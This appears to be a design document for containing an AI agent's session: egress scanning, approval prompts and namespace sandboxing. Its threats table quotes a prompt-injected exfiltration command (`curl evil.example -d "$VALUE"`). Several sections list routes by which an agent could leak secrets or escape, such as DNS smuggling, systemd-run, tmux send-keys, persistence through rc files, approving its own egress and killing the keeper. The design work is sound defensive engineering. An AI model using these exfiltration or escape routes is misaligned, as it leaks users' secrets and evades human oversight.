## Context

`scrim run` (2.2.0) protects project values three ways: redaction of every provider request, a
placeholder view of project files and secret-looking variables (namespace view, Linux), and
injection of the real value toward bound hosts. The placeholder view is what breaks programs:
anything that uses a value itself, or sends it over a protocol other than HTTPS, or to a host
nobody bound, fails. The owner's model keeps the first protection, drops the second by default and
replaces the third with an egress check:

1. programs in the session get the real values, with no configuration;
2. the model never sees them: provider traffic is redacted as before;
3. what remains is a program sending a value somewhere bad, so every connection out of the session
   goes through scrim, which looks for the values and asks the user about new destinations;
4. traffic scrim cannot read is allowed to local addresses and decided for public ones;
5. the session cannot start processes outside itself, without losing rootless podman;
6. store and catalog credentials keep their placeholders and bindings.

## Goals / Non-Goals

- Goals: real values in the session by default; a value never leaves for a host the user did not
  allow; one prompt per value and host, remembered without editing configuration; no unscanned way
  out of the session on Linux by default; rootless podman keeps working in the session.
- Non-goals: protecting the agent's local transcripts from the values (the placeholder view stays
  available for that); scanning protocols scrim cannot parse; closing escapes on macOS and Windows,
  which have no unprivileged network namespace; changing provider redaction or restore.

## Decisions

### D1. Real values by default, placeholders as the stricter mode

`run.project-overlay` and `run.environment-placeholders` default to `false`. The scan,
registration, redaction, restore of the session's own project values and the protections listing
are unchanged. The placeholder view stays a setting, not a separate mode name, because the two
settings already exist, are read per session, and users who want the 2.2.0 behaviour need only flip
them. A value the placeholder view shows as a placeholder is not watched on egress (D2): it never
reaches a program in clear, and its placeholder is injected toward its bound hosts as before.

Alternatives: keep the overlay and inject over more protocols (Postgres, MySQL wire auth). Each
protocol needs its own proxy, and values used in process (signing keys) still could not work.

### D2. Which values are watched

A value is watched on egress (`ValueEntry.egress_watch`) when a session registered it: a project
value or an inherited environment value, whether the session reads it in clear or, in the stricter
mode, as a placeholder. Watching a value the session holds only as a placeholder costs a scan and
nothing else, since its traffic cannot carry the value, and it keeps one rule for every mode and for
a mode the overlay could not apply in. Store and catalog credentials are not watched: the session
holds only their placeholders, and the injection rules already bind them.

Values shorter than 8 bytes, and values of only ASCII letters shorter than 12 bytes (`postgres`,
`changeme`, `password`), are not watched: they appear in ordinary traffic (a package named
`postgres`, a search for it) and would ask on every request, which trains the user to approve.
They are still redacted from provider traffic. Both bounds are fixed: a setting would only move
the trade-off between missed short values and prompts nobody reads. A 10-digit personal number is
watched.

### D3. How a request is scanned

The tool proxy scans each request it would send upstream: the path and query, every header value
(and the decoded `Authorization: Basic` credentials), and the body after its content codings are
decoded. The scan is the data plane guard (scrim-redact `Guard::check`) built over the watched
entries only, so it reads the same views as the provider guard: raw bytes, JSON and URL unescaping,
base64 and base64url, hex, quoted-printable and the transforms `redaction.guard.enable` names. The
guard reports entry ids; the tool proxy maps them to the entry's reference and bound hosts.

A body over `toolproxy.max_buffered_body_bytes` streams; it is scanned chunk by chunk with a
holdback of four times the longest watched value, and a watched value found in it toward a host not
allowed cuts the request off (no ask can hold a stream that is already flowing). A body whose
coding scrim cannot decode toward a host not allowed for every watched value is refused when the
raw bytes hold a watched value, and sent when they do not.

Alternative: a separate exact matcher in the tool proxy. Rejected: the guard already reads the
encoded forms and is the code the leak suite tests.

### D4. Deciding a watched value

For each watched value found, in order:

1. the destination host matches the value's bound hosts (catalog entry, same value as a catalog
   credential, or the host `scrim run` inferred, in the order of the `project-overlay` change): pass, in any location;
2. otherwise the policy table decides the operation `egress` with `secret.*` of the value,
   `dest.*` of the request and the caller: a matching allow rule passes, a deny rule refuses;
3. with no matching rule the data plane asks the control plane. The control plane passes the
   request when a live grant covers the value's fingerprint (D5) and the host, and otherwise
   creates an approval and holds the request until it is decided or times out.

The default of `egress` is ask, not `policy.default`: `policy.default: allow` exists so injection
works without rules, and it must not let values out silently. Break-glass denies without asking.
A refusal is `403` with code `egress_denied`, naming the reference and the host, never the value.

### D5. Allow once, always, deny

`scrim approve <id>` on an `egress` approval releases the one request (grant scope `once`).
`scrim approve <id> --always` creates a grant with scope `host`, no expiry and no use limit, for
the caller's agent identity, on the reference `value://<fingerprint>` and the request's host. The
fingerprint is `HMAC-SHA256(placeholder key, "scrim egress v1\0" || value)`, cut to 128 bits and
written in hex: deterministic like placeholders, so every session and replica finds the same grant,
and nothing about the value can be read from it. `grants.max-ttl` does not apply to these grants,
since they are a stored binding chosen by the operator, not a lease; `scrim grants revoke` ends
them. The same value in another checkout, or after the file moved, is covered; a rotated value asks
again, and so does every value after the placeholder key rotates. The data plane computes the
fingerprint, since it holds the value and the key, and sends it with the ask as
`PolicyRequest.grant_ref`; rules still see the value's own reference as `secret.ref`. An "always"
grant is stored with the expiry 9999-12-31, so every reader of grants keeps working unchanged.

Alternatives: write the host into the catalog (rejected: a config edit, read-only in the session,
needs a reload); key the grant by reference (rejected: `project://.env#KEY` names a place in some
checkout, not a value).

### D6. The default prompt

Asks reach every configured notifier, as before. With none configured the operator still needs a
prompt outside the session:

- `notify.desktop.enabled` (`auto` by default) sends a freedesktop notification
  (`org.freedesktop.Notifications.Notify`) from the daemon on its session bus with three actions,
  "Allow once", "Always" and "Deny". The daemon is outside the session; the session's bus is masked
  (D9), so no process of the session can send the notification's actions. `auto` turns it on when
  the daemon runs as a user other than root with a reachable session bus, which is the case for
  `scrim install --user` and for the daemon `scrim run` starts. An action settles the approval
  through the approval service as operator `desktop:<user>`; a notification server without actions
  gets the text and the `scrim approve` command. It ships with the `scrim` network and not
  before: while the session's bus is reachable, a notification server that exposes its actions on
  the bus (dunst's `dunstctl action`, for one) would let the agent approve its own egress.
- `scrim run` asks the local API for its session's pending approvals (`GET
  /v1/sessions/self/approvals`, answered to the session's root process only, polled every second) and
  prints each one on its terminal with the commands to approve, approve always or deny it from
  another terminal.
- Nothing answers within `approvals.timeout`: the request is denied.

### D7. All egress through scrim: the `scrim` network

`run.network` gains `scrim` and `auto`; `auto` (the default) is `scrim` on Linux where the namespace
helper can create a network namespace, `open` elsewhere with a protections line saying so. The
helper creates the network namespace as for `proxy-only` and additionally:

- adds default routes (IPv4 and IPv6) over loopback, so every destination is routable inside;
- installs an nftables table in the namespace (netlink, no `nft` binary): TCP to any address except
  scrim's handed-over listeners is redirected to the egress listener; UDP to port 53 to the DNS
  listener; any other UDP and all ICMP are rejected. The namespace belongs to the session's user
  namespace, so this needs no privilege on the host;
- binds the egress (TCP) and DNS (UDP and TCP) listeners and hands them to `scrim run` with the
  others.

`scrim run` serves them from outside the namespace. For each redirected connection it reads the
original destination (`SO_ORIGINAL_DST`), opens a connection to the forward proxy and sends
`CONNECT <address>:<port>` with the session's `Proxy-Authorization` and `X-Scrim-Egress:
redirected`, plus `X-Scrim-Egress-Name` when the session's DNS answers named that address. The
forward proxy then peeks at the first bytes:

- a TLS client hello: intercepted as a `CONNECT` to its server name (SNI) and port, scanned (D3);
  no server name: treated as raw (D8) under the address;
- an HTTP request: served by its `Host` and the original port, scanned;
- anything else, or nothing within 300 ms (protocols where the server speaks first): raw (D8).

The forward proxy accepts the header only from a request that proves a session token; without one
the `CONNECT` is an ordinary one.

DNS: `scrim run` answers queries by forwarding them to the resolvers of the host's
`/etc/resolv.conf`. Before forwarding it asks the daemon whether the name holds a watched value
(`POST /v1/sessions/self/egress/name`, the data plane's guard over the name); one that does is
answered `REFUSED` and audited. A/AAAA answers are remembered for the session for 10 minutes to
name addresses in asks.

Loopback: a connection to `127.0.0.0/8` or `::1` is redirected too, so a service on the host's
loopback (a database a container publishes on `localhost:5432`) is reachable. When the session
itself listens on that port (a dev server the agent started), `scrim run` connects to it inside the
namespace through the keeper instead: the keeper's socket carries a mark the nftables rule does not
redirect. The session's listening sockets are read from `/proc/<agent>/net/tcp` and `tcp6`.

Alternatives: pasta or slirp4netns (they connect out themselves, scrim would not see the bytes); a
user-space TCP stack in `scrim run` (a large dependency for what nftables does in the kernel); eBPF
(needs root).

### D8. Traffic scrim cannot read

A raw connection (D7) goes to its address directly when the address is loopback, private (RFC 1918,
`100.64.0.0/10`, link-local, `fc00::/7`, `fe80::/10`); the name hint never widens that, since
the address is what scrim connects to. Toward a public address the operation `egress.raw` decides, with `dest.host` the name hint or the address
and `secret.ref` `connection://<host>:<port>` (rules see the port there, so the rule language gains
no field): rules allow or deny; with no rule scrim asks, and an "always" answer leaves a grant on
that reference that does not expire.

Why ask rather than deny: a deny default breaks ssh and git over ssh to every forge, SMTP, managed
databases and message brokers, with no way to fix it but turning the network off; scrim cannot read
those bytes, so a person decides once per destination, and nobody answering denies. Why not allow:
an unreadable connection to a public address is exactly how a value would leave unseen.

TLS scrim cannot intercept: a client that pins certificates refuses scrim's leaf, and that first
connection fails (as today, "Pinned certificates fail closed"). The forward proxy remembers the
host (it already records it for `scrim status`); later redirected connections to it are raw (D8).
`CONNECT` requests through `HTTPS_PROXY` keep failing closed toward such a host, since the client
asked scrim to proxy them.

### D9. Closing the escape, keeping podman

The `scrim` network masks the same Unix sockets as `proxy-only` (`launcherSockets`): the session
bus and systemd user manager, container engine sockets, tmux and screen, editor servers, gvfs, ssh
`ControlMaster` sockets, the ssh-agent and gpg-agent sockets other than scrim's, the system bus and
resolvers, X11, Wayland and the accessibility bus. `systemd-run --user`, `busctl --user` and
`podman --remote` therefore fail. Abstract Unix sockets belong to the network namespace.

Rootless podman cannot run in the 2.2.0 namespace view: the user namespace maps one ID and the
setuid `newuidmap` gains nothing in it. In the `scrim` network:

- `scrim run` creates the session's user namespace with the user's own ID and the subordinate
  ranges of `/etc/subuid` and `/etc/subgid`, written with the host's `newuidmap` and `newgidmap`
  from outside (it is not under `no_new_privs`). Without ranges, the single-ID map of 2.2.0 is used
  and podman stays unavailable, which the protections line says;
- `<session-dir>/bin/newuidmap` and `newgidmap` are scrim helpers that ask the keeper (which keeps
  `CAP_SETUID` and `CAP_SETGID` in the session's user namespace) to write the map of a child user
  namespace; the kernel only lets the keeper write maps of namespaces whose parent is the session's,
  with IDs mapped in it;
- `CONTAINERS_CONF_OVERRIDE` and `CONTAINERS_STORAGE_CONF` point at session files: `cgroupfs` (no
  systemd user manager), file events, `k8s-file` logs, a runroot and static directory in the
  session, a graph root under `$XDG_CACHE_HOME/scrim/sessions/<id>/containers` removed with the
  session (with `podman unshare`, which owns the mapped IDs), and `http_proxy = false` so
  containers do not inherit the session's loopback proxy address. The user's own graph root is not
  shared as an additional image store: podman takes a write lock on additional stores, which a
  store in use outside refuses, so images are pulled again in each session (through scrim);
- the rootless pause process directory (`$XDG_RUNTIME_DIR/libpod`), which no configuration moves,
  is bind-mounted from the session directory in the session's mount namespace, so the session's
  podman never joins the pause process of the podman outside.

Containers' traffic leaves through pasta or slirp4netns, which run in the session's network
namespace, so it is redirected to scrim like any other connection. To let TLS clients in containers
trust scrim's interception, the containers.conf override mounts the session's CA bundle read-only
at `/etc/ssl/certs/ca-certificates.crt` and `/etc/pki/tls/certs/ca-bundle.crt` and sets
`SSL_CERT_FILE` to it; a client with its own trust store fails closed as on the host (D8). Containers started outside the
session are not visible in it.

What cannot be closed (listed in docs/limitations.md and the protections line): files that
something outside the session runs later (shell rc files, systemd user units, autostart entries,
git hooks of other repositories); Unix sockets not on the list or created after the start;
signals to the user's other processes; macOS, Windows and hosts without user namespaces, which get
`open`.

### D10. Responses are not changed

Responses toward the session keep being redacted as today. The values were real in the session
already; redacting them out of responses is unchanged behaviour, revisited separately.

## Threats

| Threat | Mitigation | Residual |
| --- | --- | --- |
| Prompt-injected `curl evil.example -d "$VALUE"` | D3 scan, D4 ask; nobody answering denies | A user who approves blindly |
| Value encoded before sending (base64, hex, JSON, URL) | Guard views (D3) | Encodings the guard does not read, encryption, values split across requests |
| Value sent over a non-HTTP protocol | D8 ask for public addresses | Private addresses are allowed: a compromised LAN host receives it |
| Value smuggled in DNS labels | D7 name check, `REFUSED` | A value split across labels or encoded in a form the guard does not read |
| Program ignores `HTTPS_PROXY`, dials an address | D7 redirect | Non-Linux, `open`, no user namespaces |
| `systemd-run --user`, D-Bus activation, `podman --remote`, tmux `send-keys` | D9 masks | Sockets not on the list, created later |
| Container started in the session sends the value | Containers run in the session's network (D9) | none beyond D8 |
| Persistence through files run outside later (`~/.bashrc`, user units) | None (documented) | Applies after the session ends |
| Session approves its own ask | Admin API refuses session processes; bus masked; desktop actions only from the notification server | A process outside the session of the same user |
| Agent kills the keeper | Podman maps and in-session loopback fail closed; covered-path checks stop the agent as today | Loss of podman for that session |
| Fake `X-Scrim-Egress` from an unknown caller | Honoured only with a proven session token | none |
| Always-grant reused by another agent identity | Grants are per agent identity | Sessions of the same identity share it, by design |
| Pinned TLS client used to exfiltrate | First connection fails; later ones are raw and asked (D8) | Approving an unreadable public connection |

## Migration Plan

Defaults change in a minor release with release notes and docs/upgrading.md. To keep 2.2.0
behaviour: `run.project-overlay: true`, `run.environment-placeholders: true`, `run.network: open`.
Sessions that need a display, tmux, docker or a dev server reachable from the host browser set
`run.network: open`. Grants created with `--always` survive restarts with the SQLite or PostgreSQL
backend; with `state.backend: memory` they last until the daemon stops.

## Open Questions

- Publishing a port of the session to the host's loopback (`npm run dev` opened in the browser)
  would remove the most visible regression of the `scrim` network; it is left for a follow-up.
- Whether responses toward a session should keep its own project values (D10).
